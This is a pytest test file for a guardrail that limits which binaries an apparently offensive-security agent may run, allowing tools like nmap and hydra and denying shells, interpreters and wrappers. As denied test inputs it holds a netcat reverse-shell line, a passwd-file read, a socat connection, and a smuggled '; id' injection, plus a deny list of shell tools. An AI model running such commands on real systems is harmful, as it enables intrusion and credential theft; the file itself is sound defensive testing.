"""Binary allowlist: an agent must never launch an interpreter / shell / wrapper."""
import pytest

from offense.guardrails import INTERPRETERS_DENY, binary_allowed, binary_of, classify_binary

ALLOW = {"nmap", "smbclient", "hydra", "gobuster", "dig", "curl"}


@pytest.mark.parametrize("cmd,name", [
    ("nmap -sV 10.10.10.10", "nmap"),
    ("/usr/bin/nmap -p- 10.0.0.1", "nmap"),
    ("smbclient -L //10.10.10.10 -N", "smbclient"),
    ("NMAP -sV 10.0.0.1", "nmap"),
])
def test_allowed(cmd, name):
    assert binary_allowed(cmd, ALLOW) == (True, name)


@pytest.mark.parametrize("cmd", [
    "bash -c 'cat /etc/passwd'",
    "python3 -c 'print(1)'",
    "python3.11 -c 'print(1)'",
    "/usr/bin/python3 -c 'x'",
    "perl -e 'x'",
    "env nmap -sV x",
    "sudo nmap x",
    "busybox sh",
    "nc -e /bin/sh 10.10.10.10 4444",
    "ssh root@10.10.10.10",
    "socat - tcp:10.0.0.1:23",
    "bash5 -i",
])
def test_denied_interpreters(cmd):
    ok, msg = binary_allowed(cmd, ALLOW)
    assert ok is False
    assert "not allowed" in msg


def test_deny_wins_even_if_in_allow():
    ok, msg = binary_allowed("python3 x", ALLOW | {"python3"})
    assert ok is False and "not allowed" in msg


def test_unknown_binary():
    ok, msg = binary_allowed("foobar --x 10.10.10.10", ALLOW)
    assert ok is False
    assert "not in catalog allowlist" in msg
    assert "10.10.10.10" not in msg


def test_allow_case_insensitive():
    assert binary_allowed("nmap 10.0.0.1", {"NMAP"}) == (True, "nmap")


@pytest.mark.parametrize("cmd", ["", "   ", "nmap 10.0.0.1 ; id"])
def test_unparsable_or_empty(cmd):
    ok, msg = binary_allowed(cmd, ALLOW)
    assert ok is False
    assert msg == "unparsable or empty command"


def test_binary_of():
    assert binary_of("/usr/bin/Nmap -sV x") == "nmap"
    assert binary_of("") is None
    assert binary_of("a ; b") is None


def test_deny_constant():
    assert isinstance(INTERPRETERS_DENY, frozenset)
    assert {"bash", "python3", "env", "nc", "ssh"} <= INTERPRETERS_DENY


# --- review fixes ---------------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "/tmp/x/nmap -sV 10.0.0.1", "./nmap x", "../x/nmap x", "/usr/bin/../../tmp/nmap x",
])
def test_untrusted_path(cmd):
    ok, msg = binary_allowed(cmd, {"nmap", "nmap.exe"})
    assert ok is False and "path not allowed" in msg


def test_trusted_paths():
    assert binary_allowed("/usr/bin/nmap -sV x", {"nmap"}) == (True, "nmap")
    assert binary_allowed("nmap x", {"nmap"}) == (True, "nmap")


@pytest.mark.parametrize("cmd", [
    "python3.11 -c x", "perl5.36 -e x", "BASH -c x", '"bash" -c x',
    "strace nmap x", "proxychains nmap x", "awk 'x'", "git x", "pwsh x", "rbash x",
])
def test_more_denied(cmd):
    ok, _ = binary_allowed(cmd, {"nmap", "strace", "proxychains", "awk", "git", "pwsh"})
    assert ok is False


def test_deny_message_for_wrappers():
    for c in ("strace nmap x", "proxychains nmap x"):
        ok, msg = binary_allowed(c, {"nmap", "strace", "proxychains"})
        assert not ok and "not allowed" in msg


@pytest.mark.parametrize("name", ["phpggc", "phpunit", "perlcritic", "luac", "nodebb"])
def test_real_tools_not_prefix_blocked(name):
    assert binary_allowed(f"{name} x", {name}) == (True, name)


@pytest.mark.parametrize("args", [(" nmap x", None), (123, {"nmap"}), ("nmap x", 5),
                                  ("nmap x", [1, 2]), (None, {"nmap"})])
def test_never_raises(args):
    ok, msg = binary_allowed(*args)
    assert ok is False and isinstance(msg, str)


@pytest.mark.parametrize("name", ["nma\u212a", "nm\u00e0p", "nmap\u212a"])
def test_non_ascii(name):
    ok, msg = binary_allowed(f"{name} x", {name, name.lower(), "nmap"})
    assert ok is False and "non-ascii" in msg


def test_windows_path_refused():
    assert binary_allowed("C:\tools\nmap.exe x", {"nmap", "nmap.exe"})[0] is False


# --- classify_binary (A3) -------------------------------------------------------

@pytest.mark.parametrize("cmd,code,name", [
    ("nmap -sV 10.0.0.1", "ok", "nmap"),
    ("/usr/bin/nmap x", "ok", "nmap"),
    ("hydra -l x 10.0.0.1 ssh", "ok", "hydra"),
    ("bash -c x", "deny", "bash"),
    ("python3.11 -c x", "deny", "python3.11"),       # versioned interpreter: deny, name kept
    ("foobar --x 10.0.0.1", "not_allowed", "foobar"),
    ("", "invalid", None),
    ("nmap x ; id", "invalid", None),                # shell metachar -> unparsable
    ("./nmap x", "invalid", None),                   # classify the TEMPLATE: a path is invalid,
    ("/tmp/x/nmap x", "invalid", None),              #   NOT 'not_allowed' (binary_of would hide it)
])
def test_classify_binary(cmd, code, name):
    assert classify_binary(cmd, ALLOW) == (code, name)


@pytest.mark.parametrize("cmd,allow", [
    ("nmap x", ALLOW), ("foobar x", ALLOW), ("bash -c x", ALLOW),
    ("python3.11 -c x", ALLOW), ("", ALLOW), ("nma\u212a x", ALLOW),
    ("/tmp/x/nmap x", {"nmap"}), ("/usr/bin/nmap x", {"nmap"}),
])
def test_classify_parity_with_binary_allowed(cmd, allow):
    # The independent mirror agrees with the frozen gate on the yes/no verdict.
    code, _ = classify_binary(cmd, allow)
    ok, _ = binary_allowed(cmd, allow)
    assert (code == "ok") == ok
